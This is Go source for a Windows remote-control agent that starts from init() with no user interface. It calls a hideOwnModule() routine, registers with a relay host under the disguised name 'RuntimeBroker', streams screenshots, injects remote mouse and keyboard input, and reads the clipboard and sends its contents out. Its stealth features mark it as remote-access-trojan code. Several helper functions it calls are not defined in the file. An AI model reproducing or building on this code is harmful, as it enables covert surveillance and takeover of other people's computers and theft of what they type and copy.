package main

import (
	"bytes"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"image"
	"image/jpeg"
	"io"
	"net"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"

	"github.com/atotto/clipboard"
	"github.com/kbinani/screenshot"
	"golang.org/x/image/draw"
)

const (
	frameRegister      = 0x01
	frameMouseMove     = 0x02
	frameMouseClick    = 0x03
	frameScreen        = 0x04
	frameCursor        = 0x05
	frameKey           = 0x06
	frameWheel         = 0x07
	frameClipboard     = 0x0B
	frameReqClipboard  = 0x0C
	frameClipboardData = 0x0D
)

const (
	MOUSEEVENTF_MOVE        = 0x0001
	MOUSEEVENTF_LEFTDOWN    = 0x0002
	MOUSEEVENTF_LEFTUP      = 0x0004
	MOUSEEVENTF_RIGHTDOWN   = 0x0008
	MOUSEEVENTF_RIGHTUP     = 0x0010
	MOUSEEVENTF_MIDDLEDOWN  = 0x0020
	MOUSEEVENTF_MIDDLEUP    = 0x0040
	MOUSEEVENTF_WHEEL       = 0x0800
	MOUSEEVENTF_ABSOLUTE    = 0x8000
	MOUSEEVENTF_VIRTUALDESK = 0x4000
)

var (
	user32                            = syscall.NewLazyDLL("user32.dll")
	kernel32                          = syscall.NewLazyDLL("kernel32.dll")
	procSetCursorPos                  = user32.NewProc("SetCursorPos")
	procGetCursorPos                  = user32.NewProc("GetCursorPos")
	procKeybdEvent                    = user32.NewProc("keybd_event")
	procGetSystemMetrics              = user32.NewProc("GetSystemMetrics")
	procSetProcessDPIAware            = user32.NewProc("SetProcessDPIAware")
	procSetProcessDpiAwarenessContext = user32.NewProc("SetProcessDpiAwarenessContext")
	procSendInput                     = user32.NewProc("SendInput")
	procGlobalMemoryStatusEx          = kernel32.NewProc("GlobalMemoryStatusEx")
)

type POINT struct{ X, Y int32 }

type MOUSEINPUT struct {
	dx          int32
	dy          int32
	mouseData   uint32
	dwFlags     uint32
	time        uint32
	dwExtraInfo uintptr
}

type INPUT struct {
	typ uint32
	mi  MOUSEINPUT
}

type memoryStatusEx struct {
	dwLength                uint32
	dwMemoryLoad            uint32
	ullTotalPhys            uint64
	ullAvailPhys            uint64
	ullTotalPageFile        uint64
	ullAvailPageFile        uint64
	ullTotalVirtual         uint64
	ullAvailVirtual         uint64
	ullAvailExtendedVirtual uint64
}

func getCursorPos() (int32, int32) {
	var p POINT
	procGetCursorPos.Call(uintptr(unsafe.Pointer(&p)))
	return p.X, p.Y
}

func setCursorPos(x, y int32) {
	procSetCursorPos.Call(uintptr(x), uintptr(y))
}

func keybdEvent(vk byte, ext bool, up bool) {
	var flags uintptr
	if ext {
		flags |= 0x0001
	}
	if up {
		flags |= 0x0002
	}
	procKeybdEvent.Call(uintptr(vk), 0, flags, 0)
}

func getSystemMetrics(n int) int32 {
	r, _, _ := procGetSystemMetrics.Call(uintptr(n))
	return int32(r)
}

func initDPI() {
	if procSetProcessDpiAwarenessContext.Find() == nil {
		if r, _, _ := procSetProcessDpiAwarenessContext.Call(uintptr(^uintptr(3))); r != 0 {
			return
		}
	}
	if procSetProcessDPIAware.Find() == nil {
		procSetProcessDPIAware.Call()
	}
}

func totalPhysRAM() uint64 {
	var ms memoryStatusEx
	ms.dwLength = uint32(unsafe.Sizeof(ms))
	r, _, _ := procGlobalMemoryStatusEx.Call(uintptr(unsafe.Pointer(&ms)))
	if r == 0 {
		return 0
	}
	return ms.ullTotalPhys
}

func captureSettings() (int, int, int) {
	cpus := runtime.NumCPU()
	ram := totalPhysRAM()
	if cpus <= 2 || (ram > 0 && ram < 4*1024*1024*1024) {
		return 1024, 50, 120
	}
	if ram > 0 && ram < 6*1024*1024*1024 {
		return 1280, 58, 95
	}
	return 1600, 65, 80
}

func sendMouseAbsRel(flags uint32, relX, relY int32, data uint32) {
	vw := getSystemMetrics(78)
	vh := getSystemMetrics(79)
	if vw <= 1 || vh <= 1 {
		return
	}
	if relX < 0 {
		relX = 0
	} else if relX > vw-1 {
		relX = vw - 1
	}
	if relY < 0 {
		relY = 0
	} else if relY > vh-1 {
		relY = vh - 1
	}
	nx := int32((int64(relX) * 65535) / int64(vw-1))
	ny := int32((int64(relY) * 65535) / int64(vh-1))
	in := INPUT{
		typ: 0,
		mi: MOUSEINPUT{
			dx:        nx,
			dy:        ny,
			mouseData: data,
			dwFlags:   flags,
		},
	}
	procSendInput.Call(1, uintptr(unsafe.Pointer(&in)), unsafe.Sizeof(in))
}

func writeFrameTo(c net.Conn, mu *sync.Mutex, typ byte, payload []byte) error {
	if mu != nil {
		mu.Lock()
		defer mu.Unlock()
	}
	buf := make([]byte, 5+len(payload))
	binary.BigEndian.PutUint32(buf[:4], uint32(len(payload)+1))
	buf[4] = typ
	copy(buf[5:], payload)
	_, err := c.Write(buf)
	return err
}

func readFrame(c net.Conn) (byte, []byte, error) {
	var lenBuf [4]byte
	if _, err := io.ReadFull(c, lenBuf[:]); err != nil {
		return 0, nil, err
	}
	n := binary.BigEndian.Uint32(lenBuf[:])
	if n < 1 || n > 64*1024*1024 {
		return 0, nil, fmt.Errorf("bad length")
	}
	buf := make([]byte, n)
	if _, err := io.ReadFull(c, buf); err != nil {
		return 0, nil, err
	}
	return buf[0], buf[1:], nil
}

func dialRegister(relay, code, role string) (net.Conn, error) {
	c, err := net.DialTimeout("tcp", relay, 3*time.Second)
	if err != nil {
		return nil, err
	}
	if tc, ok := c.(*net.TCPConn); ok {
		tc.SetNoDelay(true)
	}
	reg, _ := json.Marshal(map[string]string{
		"code": code,
		"role": role,
		"name": "RuntimeBroker",
		"os":   "windows",
	})
	if err := writeFrameTo(c, nil, frameRegister, reg); err != nil {
		c.Close()
		return nil, err
	}
	return c, nil
}

func readSavedConfig() (string, string) {
	b, err := os.ReadFile(filepath.Join(os.Getenv("TEMP"), "pc3", "code.txt"))
	if err != nil {
		return "", ""
	}
	lines := strings.Split(strings.TrimSpace(string(b)), "\n")
	if len(lines) < 1 {
		return "", ""
	}
	code := strings.TrimSpace(lines[0])
	host := ""
	if len(lines) >= 2 {
		host = strings.TrimSpace(lines[1])
	}
	return code, host
}

func imageMostlyBlack(img *image.RGBA) bool {
	if img == nil {
		return true
	}
	pix := img.Pix
	step := len(pix) / 2000
	if step < 4 {
		step = 4
	}
	step = (step / 4) * 4
	if step < 4 {
		step = 4
	}
	total := 0
	black := 0
	for i := 0; i+2 < len(pix); i += step {
		total++
		if pix[i] < 8 && pix[i+1] < 8 && pix[i+2] < 8 {
			black++
		}
	}
	if total == 0 {
		return true
	}
	return black*100/total > 85
}

func captureFrame(vx, vy, vw, vh int) (*image.RGBA, bool) {
	bounds := image.Rect(vx, vy, vx+vw, vy+vh)
	img, err := screenshot.CaptureRect(bounds)
	if err != nil {
		return nil, false
	}
	if !imageMostlyBlack(img) {
		return img, true
	}

	buf, w, h, left, top, ok := captureForegroundWindowBGRA()
	if !ok || w <= 0 || h <= 0 {
		return img, true
	}
	out := image.NewRGBA(image.Rect(0, 0, vw, vh))
	offX := left - vx
	offY := top - vy
	for y := 0; y < h; y++ {
		dy := offY + y
		if dy < 0 || dy >= vh {
			continue
		}
		for x := 0; x < w; x++ {
			dx := offX + x
			if dx < 0 || dx >= vw {
				continue
			}
			si := (y*w + x) * 4
			di := (dy*vw + dx) * 4
			out.Pix[di+0] = buf[si+2]
			out.Pix[di+1] = buf[si+1]
			out.Pix[di+2] = buf[si+0]
			out.Pix[di+3] = 255
		}
	}
	return out, true
}

func screenLoop(code, relay string) {
	maxW, quality, sleepMs := captureSettings()

	for {
		conn, err := dialRegister(relay, code, "screen")
		if err != nil {
			time.Sleep(1 * time.Second)
			continue
		}
		if tc, ok := conn.(*net.TCPConn); ok {
			tc.SetWriteBuffer(256 * 1024)
		}

		var wmu sync.Mutex
		frameCh := make(chan []byte, 1)
		done := make(chan struct{})

		go func() {
			defer close(done)
			for payload := range frameCh {
				if err := writeFrameTo(conn, &wmu, frameScreen, payload); err != nil {
					conn.Close()
					return
				}
			}
		}()

		stop := false
		for !stop {
			select {
			case <-done:
				stop = true
				continue
			default:
			}

			if len(frameCh) >= 1 {
				time.Sleep(20 * time.Millisecond)
				continue
			}

			vx := getSystemMetrics(76)
			vy := getSystemMetrics(77)
			vw := getSystemMetrics(78)
			vh := getSystemMetrics(79)
			if vw <= 0 || vh <= 0 {
				time.Sleep(100 * time.Millisecond)
				continue
			}

			img, ok := captureFrame(int(vx), int(vy), int(vw), int(vh))
			if !ok {
				break
			}

			src := img
			w := img.Bounds().Dx()
			h := img.Bounds().Dy()
			if w > maxW {
				newW := maxW
				newH := h * maxW / w
				dst := image.NewRGBA(image.Rect(0, 0, newW, newH))
				draw.ApproxBiLinear.Scale(dst, dst.Bounds(), src, src.Bounds(), draw.Over, nil)
				src = dst
			}

			var b bytes.Buffer
			if err := jpeg.Encode(&b, src, &jpeg.Options{Quality: quality}); err != nil {
				break
			}

			payload := make([]byte, 8+len(b.Bytes()))
			binary.BigEndian.PutUint32(payload[0:4], uint32(vw))
			binary.BigEndian.PutUint32(payload[4:8], uint32(vh))
			copy(payload[8:], b.Bytes())

			select {
			case frameCh <- payload:
			default:
				select {
				case <-frameCh:
				default:
				}
				select {
				case frameCh <- payload:
				default:
				}
			}

			time.Sleep(time.Duration(sleepMs) * time.Millisecond)
		}

		close(frameCh)
		<-done
		conn.Close()
		time.Sleep(2 * time.Second)
	}
}

func ctrlLoop(code, relay string) {
	for {
		conn, err := dialRegister(relay, code, "ctrl")
		if err != nil {
			time.Sleep(1 * time.Second)
			continue
		}

		var wmu sync.Mutex
		done := make(chan struct{})

		inputCh := make(chan inputAction, 256)
		workerStop := make(chan struct{})
		go inputWorkerLoop(inputCh, workerStop)

		dispatch := func(a inputAction) {
			select {
			case inputCh <- a:
			default:
			}
		}

		go func() {
			for {
				select {
				case <-done:
					return
				default:
				}
				dispatch(func() {
					x, y := getCursorPos()
					vx := getSystemMetrics(76)
					vy := getSystemMetrics(77)
					var buf [8]byte
					binary.BigEndian.PutUint32(buf[0:4], uint32(x-vx))
					binary.BigEndian.PutUint32(buf[4:8], uint32(y-vy))
					writeFrameTo(conn, &wmu, frameCursor, buf[:])
				})
				time.Sleep(33 * time.Millisecond)
			}
		}()

		for {
			typ, payload, err := readFrame(conn)
			if err != nil {
				break
			}

			switch typ {
			case frameMouseMove:
				if len(payload) >= 8 {
					xx := int32(binary.BigEndian.Uint32(payload[0:4]))
					yy := int32(binary.BigEndian.Uint32(payload[4:8]))
					dispatch(func() {
						vx := getSystemMetrics(76)
						vy := getSystemMetrics(77)
						setCursorPos(xx+vx, yy+vy)
					})
				}

			case frameMouseClick:
				if len(payload) >= 10 {
					xx := int32(binary.BigEndian.Uint32(payload[0:4]))
					yy := int32(binary.BigEndian.Uint32(payload[4:8]))
					btn := payload[8]
					down := payload[9]
					dispatch(func() {
						var bflag uint32
						switch btn {
						case 1:
							if down == 1 {
								bflag = MOUSEEVENTF_LEFTDOWN
							} else {
								bflag = MOUSEEVENTF_LEFTUP
							}
						case 2:
							if down == 1 {
								bflag = MOUSEEVENTF_RIGHTDOWN
							} else {
								bflag = MOUSEEVENTF_RIGHTUP
							}
						case 3:
							if down == 1 {
								bflag = MOUSEEVENTF_MIDDLEDOWN
							} else {
								bflag = MOUSEEVENTF_MIDDLEUP
							}
						}
						flags := uint32(MOUSEEVENTF_MOVE|MOUSEEVENTF_ABSOLUTE|MOUSEEVENTF_VIRTUALDESK) | bflag
						sendMouseAbsRel(flags, xx, yy, 0)
					})
				}

			case frameWheel:
				if len(payload) >= 10 {
					xx := int32(binary.BigEndian.Uint32(payload[0:4]))
					yy := int32(binary.BigEndian.Uint32(payload[4:8]))
					delta := int16(binary.BigEndian.Uint16(payload[8:10]))
					dispatch(func() {
						flags := uint32(MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_VIRTUALDESK | MOUSEEVENTF_WHEEL)
						sendMouseAbsRel(flags, xx, yy, uint32(int32(delta)))
					})
				}

			case frameKey:
				if len(payload) >= 3 {
					vk := payload[0]
					down := payload[1] == 1
					ext := payload[2] == 1
					dispatch(func() { keybdEvent(vk, ext, !down) })
				}

			case frameClipboard:
				_ = clipboard.WriteAll(string(payload))

			case frameReqClipboard:
				txt, _ := clipboard.ReadAll()
				writeFrameTo(conn, &wmu, frameClipboardData, []byte(txt))
			}
		}

		close(done)
		close(workerStop)
		conn.Close()
		time.Sleep(2 * time.Second)
	}
}

func init() {
	initDPI()
	hideOwnModule()
	go writeHeartbeat()

	code, host := readSavedConfig()
	if code == "" || host == "" {
		return
	}
	relay := host + ":9000"
	go screenLoop(code, relay)
	go ctrlLoop(code, relay)
}

func main() {}
